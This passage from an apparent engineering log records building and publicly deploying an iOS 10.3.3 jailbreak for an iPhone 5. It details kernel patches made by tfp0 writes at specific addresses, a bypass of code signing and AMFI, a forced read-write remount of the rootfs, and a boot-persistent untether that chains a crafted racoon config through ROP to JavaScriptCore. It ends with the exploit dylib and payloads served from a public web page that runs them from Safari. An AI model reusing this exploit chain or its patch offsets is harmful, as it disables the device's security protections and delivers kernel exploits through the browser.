   getter for the bitfield at `0x80454a68`; on this device it reads
   `0x00000000`, so `_mapForIO` at 0x80cca16e refuses partition-0 writes
   before the byte check.  Setting bit 0 (`kPEICanHasAssertions`) with a
   tfp0 write to that BSS word makes the gate pass.  This is RAM-only and
   resets on reboot.

3. HFS read-only state: taking `hfsmp` from the root mount struct
   (`mp+0x8b4`) and clearing `HFS_READ_ONLY` (bit 0 at `hfsmp+0x00`) and
   `MNT_RDONLY` (bit 0 at `mp+0x38`) lets the VFS/HFS accept the write
   without calling mount(2).  mount(2) cannot be used: with the LwVM lock
   cleared its own writes proceed and it does not return inside the
   exploit's teardown window.

Result (n=85, one 7-byte file + fsync + sync):

    journal before: flags=0x200000 abort=0 start=end=0x75000 seq=0xcc0831
    journal after:  flags=0x200000 abort=0 start=0x75000 end=0x80000
                    seq=0xcc0832  async=1

No JOURNAL_INVALID, no abort, transaction space and sequence both advanced.
This is the first proven journaled write to the rootfs on this device.

Caveat: bit 0 of the PE config word is kPEICanHasAssertions (exceptional
conditions panic instead of printf) for the session; it resets at reboot.
The LwVM byte and mount flags also reset at reboot.

## 171. Untether boot failure root cause: /etc/racoon/stage2 missing

Decoding the tar's /var/root/procyon/stage1/part1.conf with stage1.c's
encoding (mode_cfg dns4 = addr - lcconf_counter; timer fields = the 32-bit
word writes) recovers:

    stack_base = 0x38230000
    DSC path   = /System/Library/Caches/com.apple.dyld/dyld_shared_cache_armv7s
    stage2     = /etc/racoon/stage2
    len        = 4,937,338 bytes (racoon grooming + ROP + slide range)

procyon/src/stage2.c gen_stage2() writes /etc/racoon/stage2 and the ROP
inside part1.conf opens that path, then rop_dlopen(JavaScriptCore) and
open(/var/root/procyon/stage3.bin). main.c's uninstall removes
/etc/racoon/stage2.

Our __procyon.tar contains /var/root/procyon/stage2 (524288 = 0x80000)
but NOT /etc/racoon/stage2. So the ROP's open fails, stage2 never loads,
JavaScriptCore is never dlopen'd, the untether JS never runs, racoon exits
and launchd respawns it every ~10 s. That is exactly the observed boot:
loader loop, no procyon logs, no SpringBoard, no self-reboot.

Fix: during install, copy /var/root/procyon/stage2 to /etc/racoon/stage2
(mode 0777), verify size 0x80000, sync. This is the file gen_stage2 would
have created. With it present the ROP can continue to stage2/JSC and the
untether can zero the MAC hooks and bring up SpringBoard.

## 172. First successful boot: untether JS reached the success path

Install (n=91, run_jb4): stage2 copy rc=0 size=0x80000, stock
disabled.plist restored rc=0, verify all 1, sha2ok=1 stage3shaok=1,
tools launchctl=0 killall=0, stock_disabled_size=331.

After the reboot the phone reached SpringBoard (no loop, no self-reboot).
syslog at boot: WiFi firmware loader ran as
`wifiFirmwareLoaderLegacy_orig[115]` at +0:37, loaded centennial.trx,
AirPort enabled, exited 0. That is exactly untether/src/main.js:224-226:

    namecache_swap_vnode(disabled.plist, disabled_orig.plist);
    namecache_swap_vnode(loader, loader_orig);
    run_binary("/usr/libexec/wifiFirmwareLoaderLegacy_orig");

`main()` only reaches those lines when jailbreak() (its own exploit +
apply_patches + set_permissions + remount_rootfs) returned 0; on failure
it calls reboot() and exits. No reboot loop, and the _orig loader ran,
so the boot exploit chain (part1.conf ROP -> /etc/racoon/stage2 ->
JavaScriptCore -> stage3.bin -> untether JS) completed.

Daybreak's disabled.plist catch is why the UI is visible: launchctl and
killall are absent on clean stock, so load_daemons() is a no-op, but the
stock launchd job list kept SpringBoard/backboardd enabled.

Next: read-only statecheck to confirm the kernel is patched from the
untether (not our payload): proc_enforce at 0x803fe20c, mapForIO words,
mount patch, AMFI sites, PEIC, and /var/root/procyon/logs/*.

## 173. Exec gate proven; stage0 + APT installed from WebContent

Statecheck (n=92) confirmed the untether's own kernel patches in RAM:
proc_enforce 0x803fe20c = 0; mapForIO site 0x80cca184 now
`00 20 00 bf 00 bf 00` (movs r0,#0 + NOPs) where the file has
`db f8 04 01 90 f8 20 00`; AMFI site 0x807ea040 now `bf00 bf00`
where the file has `11 f0 00 7f 09 d1`; csops site NOP'd; uid=0.

Exec tests (n=93/94):
- `/bin` contains only df, ps; `/usr/bin` 11 tools; no shell, no dpkg,
  no tar, no launchctl, no killall. The first spawn returned pr=2
  (ENOENT) because the target did not exist, not because of policy.
- Spawning the stock loader produced
  `pr=0 pid=201`, `wait wr=201 ws=0x0 exited=1 code=0 sig=0`.
  A signed stock binary execs from WebContent as root with the
  untether's MAC/AMFI/CS patches in place.

stage0 bootstrap (n=95/96/97): pushed stage0.tar (11,510,784 bytes,
sha256 77c94f1b...), extracted to / with the in-process ustar
extractor: `extract rc=0 errs=0 fsync=0`, then /usr/bin/dpkg 245648,
/bin/bash 567632, /bin/sh, /bin/tar, /var/lib/dpkg/status 4710.
Rootfs write probe: fd=15, write=7 -> the untether's boot mount is rw.

First dpkg -i stopped with "dpkg: warning: 'launchctl' not found in
PATH or not executable" - iOS dpkg checks for launchctl even though it
only needs /bin/sh. Fix: 17-byte `/bin/launchctl` stub (`#!/bin/sh` +
`exit 0`, 0755). It satisfies the check and keeps load_daemons() a
no-op, because /usr/bin/killall is still absent (no respring).

Result: `dpkg -i gnupg berkeleydb` exit 0; `dpkg -i apt7-lib apt7-key
apt7` exit 0; `apt-get --version` exit 0; `dpkg --audit` exit 0.
gnupg_1.4.8-4 was the one missing dependency (sha256 9ead71f6...).

## 174. Breakfast installed; untether layout verified intact

`dpkg -i com.breakfast.app.deb` exit 0; dpkg-query:
`Status: install ok installed`, Version 1.1.0.
/usr/libexec/breakfast/breakfast-helper 53872 mode 4755;
/etc/apt/sources.list.d/breakfast.list 33 bytes; Breakfast.app present.

Untether layout after all writes:
loader -> /usr/sbin/racoon, _orig 39888 0755,
racoon.conf -> /var/root/procyon/stage1/part1.conf,
/etc/racoon/stage2 524288 0777, disabled.plist 331,
disabled_orig.plist 331 (both stock; mode 0400 through the namecache
swap at boot).

Remaining: acceptance reboot, then check that the untether still
brings SpringBoard up with stage0/Breakfast present, and that
load_daemons() running /bin/bash now (it exists) is harmless.

## 175. Acceptance boot: untethered, repo-booted, bootstrap present

Power-cycle with stage0 + APT + Breakfast installed. syslog:
`wifiFirmwareLoaderLegacy_orig[116]` ran at 13:26:03 and exited 0,
SpringBoard[49] and backboardd[63] alive, home screen, Safari usable.
No reboot loop, no respring.

Post-boot read-only check (run_up2, landed on the 3rd attempt - the JIT
landing is flaky, the device state is not):

    up: uid=0 pe=0 map=bf002000 bf00bf00 amfi=bf00bf00 csops=bf00bf00
    up: breakfast-helper 53872 4755 uid=0
    up: /usr/bin/dpkg 245648 0755; /bin/bash 567632 0755
    up: /bin/launchctl 17 0755 (stub); stage2 524288 0777
    up: loader -> /usr/sbin/racoon
    up: dpkg --version r=0 exit=0
    up: bash r=0 exit=0
    up: procyon logs dir empty

So each boot: launchd -> loader symlink -> stock racoon parses the
crafted part1.conf -> ROP -> /etc/racoon/stage2 -> JavaScriptCore ->
stage3.bin -> untether JS -> its exploit + patches + remount ->
namecache swaps -> stock loader runs -> SpringBoard.

Standing constraints:
- keep the stock disabled.plist; procyon's disabling plist plus the
  stub launchctl would recreate the old headless loop;
- /bin/launchctl is a 17-byte stub: dpkg's prerequisite check passes
  but launchctl enable/load are no-ops;
- no killall on stock, so no respring from load_daemons;
- do not install the procyon deb (its postinst would re-run install).

## 176. Breakfast installed but no home-screen icon: diagnostics

The bundle is valid (armv7, MinimumOSVersion 5.0, icons present,
LC_CODE_SIGNATURE with CSMAGIC_EMBEDDED_SIGNATURE), installed at
/Applications/Breakfast.app. dpkg installed it before the acceptance
reboot, yet the icon is absent. That is the known dpkg-install case:
iOS keeps the application database in
/var/mobile/Library/Caches/com.apple.mobile.installation.plist and the
SpringBoard icon caches; a reboot alone may not rescan /Applications, so
`uicache` (uikittools) is required.

uikittools 1.1.12 ships /usr/bin/uicache, which rebuilds the DB and runs
`killall -SIGSTOP SpringBoard`, `killall lsd`, `killall installd`,
`killall -SIGCONT SpringBoard`. Stock has no killall, so a killall
implementation is needed. Built /tmp/kt/killall.c (armv7, sysctl
KERN_PROC_ALL, p_comm match, -SIG parsing) and pushed it with
uikittools for the fix run.

Also confirmed from both researchers: procyon's print_log writes only to
stdout/stderr, so an empty /var/root/procyon/logs is expected; and
/Library/LaunchDaemons is not in the embedded launchd cache, so the stub
launchctl means those daemons do not auto-load (Breakfast is an app, so
unaffected).

## 177. Breakfast icon: LSApplicationWorkspace registration via uicache

iOS 10 has no /var/mobile/Library/Caches/com.apple.mobile.installation.plist
on this device (stat ok=0), so the old "delete the plist + respring"
method does nothing: purge matched 0 files. The registry is the
LaunchServices database, and the only correct way to add a dpkg-installed
bundle is LSApplicationWorkspace registration.

uikittools 1.1.12 provides /usr/bin/uicache, which dlopens
LSApplicationWorkspace and calls registerApplicationDictionary: for every
/Applications bundle, then clears the icon caches and would killall
SpringBoard/lsd/installd (those killall calls fail on stock, no effect).

Sequence that worked:
1. ICONFIX: delete /var/mobile/Library/SpringBoard/IconState.plist
   (removed=1) and any matching cache files (removed=0 on this build).
2. ICONREG: dpkg -i --force-depends uikittools (dep firmware (<< 8.3) is
   wrong for 10.3.3; the alternative com.saurik.patcyh is not needed for
   uicache), then /usr/bin/uicache with no args: r=0 exit=0, ~23 s, no
   output.
3. The icon appeared immediately, without a reboot - uicache's
   registration plus the cleared icon state was enough.

Caveat: uicache's own killall calls are no-ops here (no killall on stock),
so it never restarts SpringBoard itself; the registration is what makes
the icon show. A reboot is a safe fallback after any future dpkg install.

## 178. Breakfast launches

Breakfast 1.1.0 opens from the home screen as uid 501 with the
root:wheel 4755 helper at /usr/libexec/breakfast/breakfast-helper and the
real apt/dpkg installed. That closes the original goal: a working,
persistent jailbreak with the user's bootstrap app, installed and driven
entirely through the private web page.

## 179. Site wiring: installer payload + page built; upload blocked on token

tessera.nnx.fyi is a Worker over KV (namespace 3dd08a1d...,
account 18e66a7b...). Its console hands off to /run.html, which fetches
the artifacts from the same origin and passes them to the dylib as a
length-prefixed blob; v0_payload.m already ingests that blob
(tf_stage_payload, SHA-256 checked) and writes the files to TMPDIR.

Built TESSERA_SITE (payload) and the multi-file page:
- stage0 extract only when /usr/bin/dpkg is absent;
- /bin/launchctl stub;
- dpkg A (gnupg, berkeleydb), B (apt7-lib, apt7-key, apt7);
- uikittools + breakfast, then uicache (icon on a fresh restore);
- then the proven untether install, including the /etc/racoon/stage2
  copy, the stock disabled.plist restore, verify, sync and reboot.
TF_MAX_DEBS went 5 -> 7 for gnupg/uikittools (hashes in items[]).
mkpage.py accepts TESSERA_NAMES so the page fetches the real file set
instead of pad.bin.

Build trap found: mode blocks end in `while (1) sleep(1)`, so any mode
still enabled above the site block made the compiler drop everything
after it as unreachable (the 95,336-byte build that silently lacked the
untether code). All mode flags are now 0 except TESSERA_SITE.

Build: /tmp/stage0/outsite2 (site.html 9,958 B, v0rtex.dylib 113,160 B,
audit ok, size 96 KB < 144 KB). Upload script:
bootstrap/worker/deploy-kv-api.sh (curl only, token from
bootstrap/.token or $CLOUDFLARE_API_TOKEN, verifies stage0/procyon
hashes, uploads file:run.html, v0map.js, v0rtex.dylib, the two tars and
seven deb: keys).

BLOCKED: /tmp/tessera/bootstrap/.token does not exist, and the cached
wrangler OAuth token expired 2026-11-28T02:49 (API 403). Nothing has
been uploaded yet.

## 180. Deployed to tessera.nnx.fyi

Token supplied through T3's private secret card (file delivery, never
printed), then bootstrap/worker/deploy-kv-api.sh uploaded 12 keys to KV
namespaces 3dd08a1dff5a4d0685ffefd34e868121 (account
18e66a7b4c9d97a38b3948d89ab0ab6f). Every PUT returned HTTP 200 and
success=true:

  file:run.html      9,958 B   file:v0map.js   7,889 B
  file:v0rtex.dylib  113,160 B file:__stage0.tar 11,510,784 B
  file:__procyon.tar 6,267,392 B
  deb: apt7-lib, apt7-key, berkeleydb, apt7,
       com.breakfast.app_1.1.0, gnupg_1.4.8-4, uikittools_1.1.12

Verified over the public host:
- https://tessera.nnx.fyi/run.html serves the multi-file page with the
  nine-name fetch list;
- /v0rtex.dylib 113,160 B, sha256 735dab7b... = local build;
- /__stage0.tar 11,510,784 B, sha256 77c94f1b... = payload constant;
- /__procyon.tar 6,267,392 B, sha256 ba35eafc... = payload constant.

Not yet run end-to-end from the site (needs one phone run). Note for
that run: the page holds stage0 + procyon + debs (~19 MB) in JS memory
before the exploit, which is the heavy part on an iPhone 5 WebContent.
The install itself is idempotent on an already-provisioned device:
stage0 is skipped (dpkg present), the same debs are no-ops, uicache
re-registers, and the untether layout is re-verified then the phone
reboots.

## 181. Console state: Jailbroken / Unsupported device, and About copy

Safari cannot see the filesystem, so the console asks the device once: the
page loads a hidden /probe.html that runs the landing and a new
TESSERA_PROBE payload. It checks /usr/bin/dpkg, /bin/launchctl,
/etc/racoon/stage2, Breakfast.app and proc_enforce, then reports over
plain HTTP (port 80 reaches the Worker) to the token-gated
/b/<token>/beacon/<id>, and the console polls /status/<id>:
jb=1 -> "Jailbroken" (button locked, check icon), no answer after three
attempts -> back to "Hold to run".

Device guard, both layers:
- UI: UA gate requires iPhone and iOS exactly 10.3.3, otherwise the
  button locks at "Unsupported device" and nothing runs.
- Kernel payload: tessera_run reads hw.machine before any write and
  refuses anything but iPhone5,1, beaconing "jb=u model=<x>" so the
  console shows Unsupported device even on a 10.3.3 non-iPhone5,1.

About text corrected for the current one-hold flow (stage0 + APT +
Breakfast + untether in one run; no "hold once more"), and RUN_PAGE
pointed at run.html (it still said run_p3.html).

Deployed: file:index.html 42,364 B; file:probe.html, probe.dylib
94,916 B, probe.js; file:run.html + v0rtex.dylib 113,396 B rebuilt with
the guard. Beacon/status verified with curl (POST /beacon/t123 ->
GET /status/t123 = "jb=1 test").

Live phone run still to do.

## 182. First full run from tessera.nnx.fyi (and two fixes it exposed)

The site run worked end-to-end: the phone fetched run.html and
v0rtex.dylib from the public host, the page packed stage0 + 7 debs +
__procyon.tar into the blob, and the payload verified every SHA-256 and
wrote them from the blob (no USB, no AFC):

    stage source=blob name=__stage0.tar 11,510,784 sha256=ok
    stage source=blob name=apt7-lib ... breakfast ... uikittools sha256=ok
    nomount: hfs_flags ... mnt_flag ...
    site: dpkg already installed; skipping stage0
    site: dpkg A/B exit=0, uikittools exit=0, breakfast exit=0
    site: uicache exit=0
    untether: verify orig_loader=1 ... stage2path=1 sha2ok=1
    untether: installed; holding 10s then rebooting

After the reboot SpringBoard came up. Two problems surfaced:

1. disabled.plist truncation. The "restore stock disabled list" step
   copied disabled_orig.plist onto disabled.plist while the untether's
   boot-time namecache swap made both names resolve to one vnode, so the
   copy truncated the file to 0 bytes (n=92: stock_disabled_size=0).
   Fixed in the payload: compare inode/size, write through disabled.tmp,
   fsync, then rename over the name; on equal content it is skipped.

2. Loader boot variance. On that boot the untether's run_binary(_orig)
   got a sandbox denial (forbidden-sandbox-reinit, deny iokit-open
   AppleBCMWLANUserClient) and exited 1, so no Wi-Fi device existed for
   that session. A plain reboot fixed it: the same boot then shows the
   canonical wifiFirmwareLoaderLegacy[136] run succeeding
   (WiFiUserClientCompleteMapping return 0, exiting 0) and
   "WiFiManager now available". So the untether's early _orig run is
   racy, but launchd's own loader job still brings Wi-Fi up.

Redeployed with the disabled-copy fix: v0rtex.dylib 113,448 B, sha256
af89825d..., run.html and v0map.js matching.
